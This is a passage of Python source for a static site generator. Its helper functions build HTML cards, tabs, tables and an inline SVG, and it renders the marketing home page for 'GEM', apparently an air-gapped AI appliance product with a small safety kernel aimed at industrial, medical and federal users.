        "github": '<path d="M8 1.5a6.5 6.5 0 0 0-2.05 12.67c.32.06.44-.14.44-.31v-1.1c-1.8.39-2.18-.87-2.18-.87-.3-.75-.72-.95-.72-.95-.59-.4.04-.39.04-.39.65.05 1 .67 1 .67.58.99 1.52.7 1.89.54.06-.42.23-.7.41-.86-1.44-.16-2.95-.72-2.95-3.2 0-.71.25-1.29.67-1.74-.07-.16-.29-.82.06-1.71 0 0 .55-.17 1.79.67a6.2 6.2 0 0 1 3.26 0c1.24-.84 1.79-.67 1.79-.67.35.89.13 1.55.06 1.71.42.45.67 1.03.67 1.74 0 2.49-1.51 3.04-2.96 3.2.23.2.44.6.44 1.21v1.79c0 .17.12.37.44.31A6.5 6.5 0 0 0 8 1.5Z" fill="currentColor"/>',
        "x": '<path d="M9.6 2h1.9L7.4 6.7 12.2 14H8.4L5.4 9.7 1.9 14H0l4.4-5.1L-.2 2h3.9l2.7 3.9L9.6 2Zm-.7 10.7h1.1L3.2 3.2H2l6.9 9.5Z" fill="currentColor" transform="translate(2 0) scale(0.92)"/>',
        "hub": '<circle cx="8" cy="8" r="5.5" stroke="currentColor" stroke-width="1.3"/><circle cx="6.2" cy="7" r="0.9" fill="currentColor"/><circle cx="9.8" cy="7" r="0.9" fill="currentColor"/><path d="M5.6 9.8c.7.9 1.5 1.3 2.4 1.3s1.7-.4 2.4-1.3" stroke="currentColor" stroke-width="1.2" stroke-linecap="round"/>',
        "grid": '<rect x="2.5" y="2.5" width="4.5" height="4.5" rx="1" stroke="currentColor" stroke-width="1.3"/><rect x="9" y="2.5" width="4.5" height="4.5" rx="1" stroke="currentColor" stroke-width="1.3"/><rect x="2.5" y="9" width="4.5" height="4.5" rx="1" stroke="currentColor" stroke-width="1.3"/><rect x="9" y="9" width="4.5" height="4.5" rx="1" stroke="currentColor" stroke-width="1.3"/>',
        "ring": '<circle cx="8" cy="8" r="5.2" stroke="currentColor" stroke-width="1.35"/>',
        "doc": '<path d="M4 2.5h5.2L12.5 5.8v7.7a1 1 0 0 1-1 1H4a1 1 0 0 1-1-1v-10a1 1 0 0 1 1-1Z" stroke="currentColor" stroke-width="1.3" stroke-linejoin="round"/><path d="M5.5 8.5h5M5.5 11h3.5" stroke="currentColor" stroke-width="1.2" stroke-linecap="round"/>',
        "bars": '<path d="M3 12.5V8.5M6.3 12.5V5.5M9.7 12.5V7M13 12.5V3.5" stroke="currentColor" stroke-width="1.4" stroke-linecap="round"/>',
        "spark": '<path d="M8 2v12M2 8h12M3.8 3.8l8.4 8.4M12.2 3.8l-8.4 8.4" stroke="currentColor" stroke-width="1.25" stroke-linecap="round"/>',
        "alert": '<path d="M8 2.5 13.8 13H2.2L8 2.5Z" stroke="currentColor" stroke-width="1.3" stroke-linejoin="round"/><path d="M8 6.5v3M8 11.2v.4" stroke="currentColor" stroke-width="1.35" stroke-linecap="round"/>',
    }
    inner = paths.get(kind, paths["ring"])
    return (
        '<svg class="dm-foot-ico" viewBox="0 0 16 16" width="16" height="16" fill="none" '
        f'aria-hidden="true" focusable="false" xmlns="http://www.w3.org/2000/svg">{inner}</svg>'
    )


def card(
    title: str,
    body: str,
    extra: str = "",
    featured: bool = False,
    code: str = "",
    accent: str = "",
    cat_trigger: str = "",
    cat_cue: str = "",
) -> str:
    cls = "atlas-card card-featured" if featured else "atlas-card"
    if accent in ("blue", "black", "pink"):
        cls += f" accent-{accent}"
    attrs = ""
    cue_html = ""
    if cat_trigger:
        cls += " cat-filter-card"
        attrs = f' data-cat-trigger="{esc(cat_trigger)}" role="button" tabindex="0"'
        if cat_cue:
            cue_html = f'<span class="cat-filter-cue">{esc(cat_cue)} {ARROW}</span>'
    code_html = f'<span class="atlas-code">{esc(code)}</span>' if code else ""
    return f'<div class="{cls}"{attrs}>{code_html}<h3>{esc(title)}</h3><p>{body}</p>{extra}{cue_html}</div>'


def band(heading: str, desc: str, inner: str, hid: str, label: str = "") -> str:
    lbl_html = f'<span class="band-label">{esc(label)}</span>' if label else ""
    d_html = f'<p class="band-desc">{desc}</p>' if desc else ""
    return (
        f'<section class="band" id="sec-{esc(hid)}" aria-labelledby="{esc(hid)}">'
        f'<div class="section-inner"><div class="band-head">{lbl_html}<h2 id="{esc(hid)}">{heading}</h2>{d_html}</div>{inner}</div>'
        "</section>"
    )


def dm_drawer(summary: str, body_html: str, meta: str = "", hid: str = "", is_open: bool = False) -> str:
    id_attr = f' id="sec-{esc(hid)}"' if hid else ""
    open_attr = " open" if is_open else ""
    meta_html = f'<span class="dm-drawer-meta">{esc(meta)}</span>' if meta else ""
    return (
        f'<details class="dm-drawer"{id_attr}{open_attr}>'
        f"<summary><span>{esc(summary)}</span>{meta_html}</summary>"
        f'<div class="dm-drawer-body">{body_html}</div>'
        "</details>"
    )


def page_visual_hero(ctx: Ctx, title: str, actions_html: str = "", subtitle: str = "", tagline_html: str = "") -> str:
    del ctx
    tag_block = f'<div class="hero-motto">{tagline_html}</div>' if tagline_html else ""
    sub_block = f'<p class="dm-subpage-sub">{esc(subtitle)}</p>' if subtitle else ""
    act_block = f'<div class="dm-gemma-hero-actions">{actions_html}</div>' if actions_html else ""
    return (
        f'<section class="dm-gemma-hero" aria-label="{esc(title)}">'
        '<div class="dm-gemma-hero-inner">'
        '<div class="dm-gemma-hero-stage">'
        f"<h1>{esc(title)}</h1>"
        f"{tag_block}"
        f"{sub_block}"
        "</div>"
        f"{act_block}"
        "</div></section>"
    )


def _wrap_subpage_categories(
    page_label: str,
    page_slug: str,
    hero_html: str,
    categories: list[tuple[str, str, str, str]],
) -> str:
    """Wrap a subpage in the Rule-of-3 3-tab interactive capsule (exact 3 categories)."""
    tab_btns = []
    panels = []
    for idx, (key, label, dot_tone, panel_html) in enumerate(categories):
        is_first = idx == 0
        tab_btns.append(
            f'<button type="button" class="dm-sub-pill{" is-active" if is_first else ""}" '
            f'role="tab" id="tab-{esc(page_slug)}-{esc(key)}" '
            f'aria-selected="{"true" if is_first else "false"}" '
            f'aria-controls="cat-{esc(page_slug)}-{esc(key)}" '
            f'data-page-cat="{esc(key)}">'
            f'<span class="cat-dot dot-{esc(dot_tone)}" aria-hidden="true"></span>'
            f"<span>{esc(label)}</span>"
            "</button>"
        )
        panels.append(
            f'<div class="page-cat-panel" id="cat-{esc(page_slug)}-{esc(key)}" '
            f'data-page-cat-panel="{esc(key)}" role="tabpanel" '
            f'aria-labelledby="tab-{esc(page_slug)}-{esc(key)}"'
            + ("" if is_first else " hidden")
            + f">\n{panel_html}\n</div>"
        )
    pill_bar = (
        '<div class="dm-sub-pills-wrap">'
        f'<div class="dm-sub-pills dm-cat-pills" role="tablist" aria-label="{esc(page_label)} categories">{"".join(tab_btns)}</div>'
        "</div>"
    )
    return (
        '<div class="dm-subpage-shell">\n'
        + hero_html
        + "\n"
        + pill_bar
        + "\n"
        + "\n".join(panels)
        + "\n</div>"
    )


def render_wayfinder_band(ctx: Ctx, current_slug: str) -> str:
    if current_slug == "home":
        return ""
    idx = next((i for i, d in enumerate(ROUTE_WAYFINDER) if d[0] == current_slug), 0)
    prev_d = ROUTE_WAYFINDER[(idx - 1) % len(ROUTE_WAYFINDER)]
    next_d = ROUTE_WAYFINDER[(idx + 1) % len(ROUTE_WAYFINDER)]
    inner = (
        '<div class="gem-wayfinder">'
        f'<a class="wayfinder-card" href="{ctx.page(prev_d[0])}">'
        '<span class="wayfinder-dir">&larr; Previous</span>'
        f'<span class="wayfinder-title">{esc(prev_d[1])}</span>'
        "</a>"
        f'<a class="wayfinder-card wayfinder-card-next" href="{ctx.page(next_d[0])}">'
        '<span class="wayfinder-dir">Next &rarr;</span>'
        f'<span class="wayfinder-title">{esc(next_d[1])}</span>'
        "</a>"
        "</div>"
    )
    return (
        f'<section class="band" id="sec-wayfinder-{esc(current_slug)}" aria-label="Section navigation">'
        f'<div class="section-inner">{inner}</div></section>'
    )


def render_geo_faq_band(slug: str) -> str:
    faqs = GEO_FAQS.get(slug)
    if not faqs:
        return ""
    items = "".join(f"<p><strong>{esc(q)}</strong><br>{esc(a)}</p>" for q, a in faqs)
    return dm_drawer("Questions", items, meta="", hid=f"faq-{slug}")


def _cmd_bar(cmd_str: str) -> str:
    return (
        '<div class="cp-cmd-bar">'
        f'<code class="cp-cmd-code">$ {esc(cmd_str)}</code>'
        f'<button type="button" class="btn btn-secondary cp-copy-btn" data-copy-cmd="{esc(cmd_str)}">Copy</button>'
        "</div>"
    )


def _render_table(
    headers: list[str],
    rows: list[list[tuple[str, bool]]],
    num_cols: set[int] | None = None,
) -> str:
    ncols = num_cols or set()
    th_html = "".join(
        f'<th scope="col" class="num-col">{esc(h)}</th>' if idx in ncols else f'<th scope="col">{esc(h)}</th>'
        for idx, h in enumerate(headers)
    )
    tr_list: list[str] = []
    for row in rows:
        tds_parts: list[str] = []
        for idx, (val, is_mono) in enumerate(row):
            classes: list[str] = []
            if is_mono:
                classes.append("mono-cell")
            if idx in ncols:
                classes.append("num-cell")
            cls_attr = f' class="{" ".join(classes)}"' if classes else ""
            tds_parts.append(f"<td{cls_attr}>{esc(val)}</td>")
        tr_list.append(f'<tr>{"".join(tds_parts)}</tr>')
    return (
        '<div class="table-wrap"><table class="cmp-table stack-table">'
        f"<thead><tr>{th_html}</tr></thead>"
        f'<tbody>{"".join(tr_list)}</tbody>'
        "</table></div>"
    )


def _svg_intel_silicon_partition() -> str:
    """Clean-room Obsidian Dark inline SVG showing the 47 KB hardware-isolated safety kernel across x86 and ARM64 silicon for ICS/SCADA, Enterprise, and Federal Band 14 missions (zero <ellipse>)."""
    return (
        '<svg class="sec-arch-svg" viewBox="0 0 760 462" role="img" '
        'aria-label="Hardware-isolated 47 KB safety kernel running directly on x86 and ARM64 silicon alongside 12 live local AI models with zero cloud egress for ICS/SCADA, Enterprise, and Federal Band 14 operations" '
        'xmlns="http://www.w3.org/2000/svg">'
        '<rect x="4" y="4" width="752" height="454" rx="16" fill="#0E1016" stroke="#262A36" stroke-width="2"/>'
        '<rect x="4" y="4" width="250" height="5" rx="2" fill="#1D4ED8"/>'
        '<rect x="255" y="4" width="250" height="5" rx="2" fill="#64748B"/>'
        '<rect x="506" y="4" width="250" height="5" rx="2" fill="#EC4899"/>'
        '<text x="28" y="38" fill="#9AA0A6" font-family="ui-monospace,monospace" font-size="11" letter-spacing="1.1">47 KB SAFETY KERNEL  |  X86 &amp; ARM64 SILICON  |  0 B HEAP  |  0 CLOUD EGRESS</text>'
        '<text x="28" y="64" fill="#F8F9FA" font-family="Google Sans Flex,system-ui,sans-serif" font-size="19.5" font-weight="700">Hardware-Isolated Safety Kernel &amp; Air-Gapped Execution Boundary</text>'
        # Core 0 Box (Blue)
        '<rect x="28" y="86" width="218" height="252" rx="12" fill="#121726" stroke="#3B82F6" stroke-width="1.8"/>'
        '<rect x="44" y="102" width="136" height="22" rx="11" fill="#1D4ED8"/>'
        '<text x="112" y="117" text-anchor="middle" fill="#FFFFFF" font-family="ui-monospace,monospace" font-size="10.5" font-weight="700">47 KB · ISOLATED</text>'
        '<text x="44" y="150" fill="#F8F9FA" font-family="Google Sans Flex,system-ui,sans-serif" font-size="17" font-weight="700">Safety Kernel Core</text>'
        '<text x="44" y="174" fill="#93C5FD" font-family="ui-monospace,monospace" font-size="12">Smaller Than C64 RAM</text>'
        '<text x="44" y="194" fill="#CBD5E1" font-family="Google Sans Flex,system-ui,sans-serif" font-size="12.5">Zero dynamic heap (0 B)</text>'
        '<text x="44" y="214" fill="#CBD5E1" font-family="Google Sans Flex,system-ui,sans-serif" font-size="12.5">Direct x86 BIOS / ISO boot</text>'
        '<text x="44" y="234" fill="#CBD5E1" font-family="Google Sans Flex,system-ui,sans-serif" font-size="12.5">ARM64 Pixel 7: 4.6 ms</text>'
        '<rect x="44" y="260" width="186" height="60" rx="8" fill="#0B0E18" stroke="#1E3A8A" stroke-width="1"/>'
        '<text x="56" y="283" fill="#93C5FD" font-family="ui-monospace,monospace" font-size="11.5">12/12 SELF-TEST PASS</text>'
        '<text x="56" y="304" fill="#E5E7EB" font-family="ui-monospace,monospace" font-size="11.5">/boot SHA-256 = 0 diff</text>'
        # Cores 1-2 Box (Black/White)
        '<rect x="270" y="86" width="220" height="252" rx="12" fill="#14161D" stroke="#64748B" stroke-width="1.8"/>'
        '<rect x="286" y="102" width="132" height="22" rx="11" fill="#1F2937" stroke="#64748B" stroke-width="1"/>'
        '<text x="352" y="117" text-anchor="middle" fill="#F8F9FA" font-family="ui-monospace,monospace" font-size="10.5" font-weight="700">CORES 1-2 · LOCAL</text>'
        '<text x="286" y="150" fill="#F8F9FA" font-family="Google Sans Flex,system-ui,sans-serif" font-size="17" font-weight="700">12 Live Local Models</text>'
        '<text x="286" y="174" fill="#E5E7EB" font-family="ui-monospace,monospace" font-size="12">Air-Gapped · 0 Egress</text>'
        '<text x="286" y="194" fill="#CBD5E1" font-family="Google Sans Flex,system-ui,sans-serif" font-size="12.5">2.17 MB HF F16 LoRA</text>'
        '<text x="286" y="214" fill="#CBD5E1" font-family="Google Sans Flex,system-ui,sans-serif" font-size="12.5">Fixed 512 MiB RAM slots</text>'
        '<text x="286" y="234" fill="#CBD5E1" font-family="Google Sans Flex,system-ui,sans-serif" font-size="12.5">Offline Ed25519 .lic &amp; USB</text>'
        '<rect x="286" y="260" width="188" height="60" rx="8" fill="#0B0D13" stroke="#334155" stroke-width="1"/>'
        '<text x="380" y="283" text-anchor="middle" fill="#E5E7EB" font-family="ui-monospace,monospace" font-size="11">85.8% SHARED KV RAM</text>'
        '<text x="380" y="304" text-anchor="middle" fill="#93C5FD" font-family="ui-monospace,monospace" font-size="10.5">12 Models · 0 Swap · 0 Cloud</text>'
        # Core 3 Box (Pink)
        '<rect x="514" y="86" width="218" height="252" rx="12" fill="#1C1119" stroke="#EC4899" stroke-width="1.8"/>'
        '<rect x="530" y="102" width="118" height="22" rx="11" fill="#EC4899"/>'
        '<text x="589" y="117" text-anchor="middle" fill="#FFFFFF" font-family="ui-monospace,monospace" font-size="10.5" font-weight="700">CORE 3 · SAFETY</text>'
        '<text x="530" y="150" fill="#F8F9FA" font-family="Google Sans Flex,system-ui,sans-serif" font-size="17" font-weight="700">Runtime Veto &amp; Audit</text>'
        '<text x="530" y="174" fill="#F9A8D4" font-family="ui-monospace,monospace" font-size="12">CRC-32C + SHA-384</text>'
        '<text x="530" y="194" fill="#CBD5E1" font-family="Google Sans Flex,system-ui,sans-serif" font-size="12.5">Dead-sensor &amp; mic veto</text>'
        '<text x="530" y="214" fill="#CBD5E1" font-family="Google Sans Flex,system-ui,sans-serif" font-size="12.5">1.0000 AUROC Backdoor Vet</text>'
        '<text x="530" y="234" fill="#CBD5E1" font-family="Google Sans Flex,system-ui,sans-serif" font-size="12.5">O(1) Instant Preemption</text>'
        '<rect x="530" y="260" width="186" height="60" rx="8" fill="#140B12" stroke="#9D174D" stroke-width="1"/>'
        '<text x="542" y="283" fill="#F9A8D4" font-family="ui-monospace,monospace" font-size="11.5">0.38 us SAFETY GATE</text>'
        '<text x="542" y="304" fill="#E5E7EB" font-family="ui-monospace,monospace" font-size="11.5">0.385 us p99 @ 64 MiB</text>'
        # Bottom Synchronous Bus + 3-Sector Mission Line
        '<rect x="28" y="354" width="704" height="84" rx="10" fill="#141722" stroke="#334155" stroke-width="1.2"/>'
        '<text x="380" y="378" text-anchor="middle" fill="#F8F9FA" font-family="ui-monospace,monospace" font-size="12" font-weight="700">PROPOSE (Local AI)  -&gt;  0.38 us VERIFY (47 KB Safety Kernel)  -&gt;  ADVISORY OUTPUT OR BLOCK</text>'
        '<text x="380" y="399" text-anchor="middle" fill="#93C5FD" font-family="ui-monospace,monospace" font-size="11">ICS/SCADA &amp; MEDICAL EQUIPMENT: Read-Only Advisory · Zero PLC/Device Actuation · Zero Cloud Egress</text>'
        '<text x="380" y="420" text-anchor="middle" fill="#F9A8D4" font-family="ui-monospace,monospace" font-size="11">FEDERAL BAND 14 / DDIL: AT&amp;T FirstNet SIM · GETS/WPS · CISA Cyber Hygiene · ITDRC · FEMA</text>'
        "</svg>"
    )


def body_home(ctx: Ctx) -> str:
    hero_stage = (
        '<section class="dm-hero-fullbleed" aria-label="GEM: Inspect, Operate, Secure">'
        '<div class="dm-hero-inner">'
        '<div class="dm-hero-copy">'
        f'<h1 class="dm-hero-title"><span class="hero-gem-lockup">{_gem_logo_svg(44)}<span>GEM</span></span></h1>'
        '<div class="hero-motto"><span class="motto-blue">Inspect</span> <span class="motto-amp">&middot;</span> <span class="motto-black">Operate</span> <span class="motto-amp">&middot;</span> <span class="motto-pink">Secure</span></div>'
        '<div class="hero-sector-strip" aria-label="Primary deployment sectors">'
        '<span class="hero-sector-pill sector-blue"><span class="sector-dot dot-blue"></span>47 KB Kernel &middot; x86 &amp; ARM64</span>'
        '<span class="hero-sector-pill sector-black"><span class="sector-dot dot-black"></span>ICS/SCADA &amp; Medical Equipment</span>'
        '<span class="hero-sector-pill sector-pink"><span class="sector-dot dot-pink"></span>Federal &middot; Band 14 &amp; CISA CyHy</span>'
        "</div>"
        '<div class="dm-hero-sub"><span class="dm-hero-flagship-lead">Air-gapped AI appliances with a 47 KB hardware-isolated safety kernel.</span>Smaller than the RAM in a Commodore 64, running directly on modern x86 and ARM64 silicon.</div>'
        '<div class="dm-hero-actions">'
        '<a class="dm-pill-white" href="#sec-home-download">Run It on Your CPU (60s)</a>'
        '<button type="button" class="dm-pill-glass hero-film-cta" data-hero-film-open>Watch Launch Film (0:25)</button>'
        f'<a class="dm-pill-glass" href="{ctx.page("gem")}#sec-gem-views">Explore All 21 Views</a>'
        "</div>"
        '<div class="os-quick-strip hero-os-strip" aria-label="Direct native OS installers and GEM Pro portal">'
        f'<a class="os-quick-btn accent-blue" href="{esc(BUY_PORTAL)}/?os=linux" target="_blank" rel="noopener noreferrer">{_os_icon_svg("linux", 18)}<span>Linux</span><span class="os-quick-ext">.deb</span></a>'
        f'<a class="os-quick-btn accent-black" href="{esc(BUY_PORTAL)}/?os=macos" target="_blank" rel="noopener noreferrer">{_os_icon_svg("macos", 18)}<span>macOS</span><span class="os-quick-ext">.dmg</span></a>'
        f'<a class="os-quick-btn accent-pink" href="{esc(BUY_PORTAL)}/?os=windows" target="_blank" rel="noopener noreferrer">{_os_icon_svg("windows", 18)}<span>Windows</span><span class="os-quick-ext">.exe</span></a>'
        "</div>"
        "</div>"
        '<div class="gem-hero-stage" data-gem-hero-stage>'
        '<div class="gem-hero-chrome">'
        '<div class="gem-hero-dots" aria-hidden="true"><span class="bar-b"></span><span class="bar-k"></span><span class="bar-p"></span></div>'
        '<div class="gem-hero-tabs" role="tablist" aria-label="Interactive live GEM workspace preview">'
        '<button type="button" class="gem-hero-tab tab-blue is-active" role="tab" aria-selected="true" data-hero-view="inspect">01 &middot; 47 KB Safety Kernel</button>'
        '<button type="button" class="gem-hero-tab tab-black" role="tab" aria-selected="false" data-hero-view="operate">02 &middot; 12 Models, 0 Swap</button>'
        '<button type="button" class="gem-hero-tab tab-pink" role="tab" aria-selected="false" data-hero-view="secure">03 &middot; ICS/SCADA, Medical &amp; Band 14</button>'
        "</div>"
        '<div class="gem-hero-chrome-right">'
        '<button type="button" class="gem-hero-film-btn" data-hero-film-open aria-controls="hero-panel-film">Film 0:25</button>'
        '<span class="gem-hero-ver">v2.8.1</span>'
        "</div>"
        "</div>"
        '<div class="gem-hero-panel" data-hero-panel="inspect">'
        '<div class="gem-hero-stage-shot">'
        f'<img src="{esc(ctx.asset("assets/screenshots/gem-bicameral-systat.webp"))}" width="1240" height="782" decoding="sync" alt="GEM live command copilot showing a local AI command proposal, 0.38-microsecond safety kernel verdict, and sealed 1-bit monochrome logic trace">'
        "</div>"
        '<div class="gem-hero-caption"><strong>47 KB Hardware Safety Kernel:</strong> Smaller than a Commodore 64\'s RAM with zero heap. Passes 12/12 self-tests on x86 and runs in 4.6 ms on ARM64 silicon, gating every command in 0.38 us.</div>'
        "</div>"
        '<div class="gem-hero-panel" data-hero-panel="operate" hidden>'
        '<div class="gem-hero-stage-shot">'
        f'<img src="{esc(ctx.asset("assets/screenshots/gem-draughts-bitboard.webp"))}" width="1240" height="782" decoding="sync" alt="GEM 16 GiB Zero-Swap Memory Arena packing 12 live local AI models across fixed 512 MiB memory slots with 85.8% shared KV memory">'
        "</div>"
        '<div class="gem-hero-caption"><strong>Air-Gapped ICS/SCADA &amp; Enterprise Density:</strong> Fixed 512 MiB memory slots and 85.8% shared KV memory pack 12 live local models (24 specialized configs) onto 16 GB with zero swap and zero cloud API keys.</div>'
        "</div>"
        '<div class="gem-hero-panel" data-hero-panel="secure" hidden>'
        '<div class="gem-hero-stage-shot">'
        f'<img src="{esc(ctx.asset("assets/screenshots/gem-presentation-suite.webp"))}" width="1240" height="782" decoding="sync" alt="GEM Native Presentation Deck Studio compiling live benchmark and security runs straight into multi-slide Obsidian Dark executive decks alongside charts and PDF briefs">'
        "</div>"
        '<div class="gem-hero-caption"><strong>ICS/SCADA, Medical Equipment &amp; Band 14:</strong> Compile verified local AI checks, read-only OT and biomedical-equipment advisories, Executive PDF briefs, and SARIF 2.1.0 feeds offline with zero egress.</div>'
        "</div>"
        '<div class="gem-hero-panel gem-hero-film-panel" id="hero-panel-film" data-hero-panel="film" hidden>'
        '<div class="gem-hero-video-wrap">'
        f'<video class="gem-hero-video" controls playsinline preload="metadata" poster="{esc(ctx.asset("assets/media/gem-launch-poster.webp"))}">'
        f'<source src="{esc(ctx.asset("assets/media/gem-launch-ad.mp4"))}" type="video/mp4">'
        "</video>"
        "</div>"
        '<div class="gem-hero-caption"><strong>Launch Film (0:25):</strong> Three bars. Blue, Black, and Pink &middot; Air-gapped AI appliances with a 47 KB hardware-isolated safety kernel running directly on x86 and ARM64 silicon.</div>'
        "</div>"
        '<div class="gem-hero-specbar">'
        '<span>47 KB Kernel &middot; 0 B Heap</span>'
        '<span>x86 BIOS/ISO + ARM64 Pixel 7 (4.6 ms)</span>'
        '<span>ICS/SCADA &amp; Medical Equipment (Read-Only)</span>'
        '<span>Band 14 &middot; CISA CyHy Ready</span>'
        "</div>"
        "</div>"
        "</div>"
        "</section>"
    )

    pillars_section = (
        '<section class="dm-band" id="sec-rule3-pillars" aria-labelledby="dm-pillars-h" data-reveal>'
        '<div class="dm-container">'
        '<div class="dm-sec-head">'
        '<div class="dm-sec-head-copy">'
        f'<h2 id="dm-pillars-h" class="dm-sec-title"><span class="section-heading-row">{_gem_logo_svg(22)}<span>Built for ICS/SCADA, Medical Equipment, and Federal missions.</span></span>'
        '<span class="dm-sec-sub">Air-gapped AI appliances with a 47 KB hardware-isolated safety kernel, running directly on modern x86 and ARM64 silicon with zero cloud egress</span></h2>'
        "</div>"
        f'<a class="dm-outline-pill" href="{ctx.page("gem")}">Explore Features</a>'
        "</div>"
        '<div class="dm-option-cards">'
        '<article class="dm-option-card opt-blue">'
        '<div class="dm-option-media">'
        f'<img src="{esc(ctx.asset("assets/screenshots/gem-dual-layer-inspector.webp"))}" width="1240" height="782" decoding="sync" alt="GEM Live Workbench with Antigravity, Claude Code, and Codex CLI tabs, ranked 10-model waterfall, Diagnostic Summary, and Output Distribution Simplex">'
        "</div>"
        '<div class="dm-option-body">'
        '<span class="rule3-kicker">01 &middot; Blue &middot; 47 KB Safety Kernel</span>'
        "<h3>Smaller than a Commodore 64's RAM on x86 and ARM64</h3>"
        "<p>Zero dynamic heap and hardware-isolated execution. Boots directly on x86 (12/12 self-test) and runs natively on ARM64 handhelds like Google Pixel 7 in 4.6 ms.</p>"
        f'<div class="dm-option-cta"><a class="dm-outline-pill" href="{ctx.page("gem")}#sec-gem-bicameral">See the Silicon Blueprint {ARROW}</a></div>'
        "</div>"
        "</article>"
        '<article class="dm-option-card opt-black">'
        '<div class="dm-option-media">'
        f'<img src="{esc(ctx.asset("assets/screenshots/gem-model-rack.webp"))}" width="1240" height="782" decoding="sync" alt="GEM Visual Model Rack showing local Ollama checkpoints, 12-model RAM fit badges, and live Antigravity CLI">'
        "</div>"
        '<div class="dm-option-body">'
        '<span class="rule3-kicker">02 &middot; Black &middot; ICS/SCADA &amp; Medical Equipment</span>'
        "<h3>Air-gapped OT, medical equipment &amp; enterprise enclaves</h3>"
        "<p>Runs read-only beside industrial PLCs and hospital medical equipment with zero actuation authority, zero cloud egress, 12 zero-swap models, offline Ed25519 keys, and SARIF 2.1.0.</p>"
        '<div class="dm-option-cta"><a class="dm-outline-pill" href="#sec-home-download">Get the Appliance Kit ' + ARROW + '</a></div>'
        "</div>"
        "</article>"
        '<article class="dm-option-card opt-pink">'
        '<div class="dm-option-media">'
        f'<img src="{esc(ctx.asset("assets/screenshots/gem-supply-chain-vet.webp"))}" width="1240" height="782" decoding="sync" alt="GEM 4-Layer Open-Weight Fine-Tune Backdoor Vetter catching secret-trigger payloads at 1.0000 Tool VPIN AUROC with 100% firewall containment">'
        "</div>"
        '<div class="dm-option-body">'
        '<span class="rule3-kicker">03 &middot; Pink &middot; Federal &amp; Band 14 Ops</span>'
        "<h3>Zero-egress AI for FirstNet Band 14, GETS/WPS &amp; FEMA</h3>"
        "<p>Keeps 700 MHz Band 14 links clear for ITDRC and FEMA teams, pairs 1.0000 AUROC backdoor defense with CISA Cyber Hygiene, and catches 94.7% of 2-bit cliffs.</p>"
        f'<div class="dm-option-cta"><a class="dm-outline-pill" href="{ctx.page("gem")}#security">Inspect ICS/SCADA &amp; Band 14 {ARROW}</a></div>'
        "</div>"
        "</article>"
        "</div>"
        "</div>"
        "</section>"
    )

    spotlight_section = (
        '<section class="dm-band" id="sec-meet-gem" aria-labelledby="dm-spotlight-h" data-reveal>'
        '<div class="dm-container">'
        '<div class="dm-sec-head">'
        '<div class="dm-sec-head-copy">'
        f'<h2 id="dm-spotlight-h" class="dm-sec-title"><span class="section-heading-row">{_gem_logo_svg(22)}<span>Smaller than a Commodore 64\'s RAM. Built for x86 and ARM64.</span></span>'
        '<span class="dm-sec-sub">No cloud GPU cluster and zero uplink required. A 47 KB hardware-isolated safety kernel verifies every command, sensor feed, and voice turn before anything reaches operators.</span></h2>'
        "</div>"
        f'<a class="dm-outline-pill" href="{ctx.page("gem")}#sec-gem-views">All 21 Live Views</a>'
        "</div>"
        '<div class="gem-spotlight">'
        '<div class="gem-spotlight-shot">'
        + _svg_intel_silicon_partition()
        + "</div>"
        '<div class="gem-spotlight-copy">'
        '<div class="gem-spotlight-list">'
        '<div class="gem-spotlight-row accent-blue">'
        "<strong>Multi-Silicon &middot; 47 KB Hardware-Isolated Safety Kernel</strong>"
        "<span>Boots directly on x86 BIOS/ISO (47.8 KB static code, 0 B heap, 12/12 hardware self-test, host /boot untouched) and runs natively on ARM64 handhelds including Google Pixel 7 Tensor G2 (4.6 ms self-test, zero root), verifying commands in 0.38 us beside 12 local models and our 2.17 MB Hugging Face LoRA.</span>"
        "</div>"
        '<div class="gem-spotlight-row accent-black">'
        "<strong>ICS/SCADA, Medical Equipment &amp; Enterprise &middot; Read-Only Air-Gap</strong>"
        "<span>Sits beside industrial control networks (Purdue L3.5) and air-gapped hospital medical equipment in strict read-only advisory mode (zero PLC or medical-device actuation authority; non-clinical), blocking dead-sensor and blank-scan hallucinations before inference with offline Ed25519 licensing and SHA-384 + SARIF 2.1.0 logs.</span>"
        "</div>"
        '<div class="gem-spotlight-row accent-pink">'
        "<strong>Federal &middot; Band 14, GETS/WPS, CISA Cyber Hygiene, ITDRC &amp; FEMA</strong>"
        "<span>Keeps 700 MHz AT&amp;T FirstNet Band 14 and GETS/WPS priority channels clear with zero-egress local AI, O(1) instant-preempt loopback voice/video comms, hardware CRC-32C link checks, and local vetting aligned with CISA Cyber Hygiene.</span>"
        "</div>"
        "</div>"
        '<div class="cta-row mt-10">'
        '<a class="dm-pill-white" href="#sec-home-download">Licensed Deployment &amp; Pro</a>'
        f'<a class="dm-outline-pill" href="{esc(BUY_PORTAL)}" target="_blank" rel="noopener noreferrer">Get GEM Pro &amp; Appliances</a>'
        f'<a class="dm-outline-pill" href="{esc(PAPERS_HUB)}/bicameral-llm-os/" target="_blank" rel="noopener noreferrer">Read 12-Page Paper</a>'
        "</div>"
        "</div>"
        "</div>"
        "</div>"
        "</section>"
    )

    systems_specs = [
        (
            "01 · Blue · 47 KB Hardware Safety Kernel",
            "blue",
            "x86 Appliances & ARM64 Field Silicon",
            "47 KB kernel, x86 & ARM64",
            "47 KB safety kernel runs on x86 and ARM64 with zero heap, 12/12 self-test, 4.6 ms Pixel 7 verification, 0.38 us gating, and signed F16 .gempack LoRAs.",
            ["47 KB (0 B Heap)", "12/12 Self-Test", "x86 + ARM64"],
            f'{ctx.page("gem")}#sec-gem-bicameral',
            "Silicon Blueprint & Setup",
            BUY_PORTAL,
            "GEM Pro Packs",
        ),
        (
            "02 · Blue · Quantization & Federal Science",
            "blue",
            "Stop Silent 2-Bit Collapse & Sensor Traps",
            "47 papers, 0.9538 AUROC, NOAA/NASA",
            "Catch 94.7% of abrupt 2-bit cliffs (0.9538 AUROC), cut memory errors 4.1x, and inspect sealed US Federal NOAA, NASA SMD, and ESA satellite model audits.",
            ["47 Published Papers", "0.9538 AUROC", "79 SymPy Proofs"],
            f'{ctx.page("research")}#sec-publications',
            "Publications & Benchmarks",
            f"{PAPERS_HUB}/",
            "Papers Library (47)",
        ),
        (
            "03 · Black · Enterprise Studio & Voice Comms",
            "black",
            "36 Apps, Coding Agents & Loopback Voice AI",
            "Whisper, Kokoro, O(1) barge-in, 127.0.0.1",
            "Unite live optics, shared Antigravity/Claude/Codex terminals, loopback voice/video comms with instant preemption and 0.9588 Audio VPIN, 10 chart types, PDF briefs, and decks.",
            ["Loopback Comms v2", "0.9588 Audio VPIN", "36 Built-In Apps"],
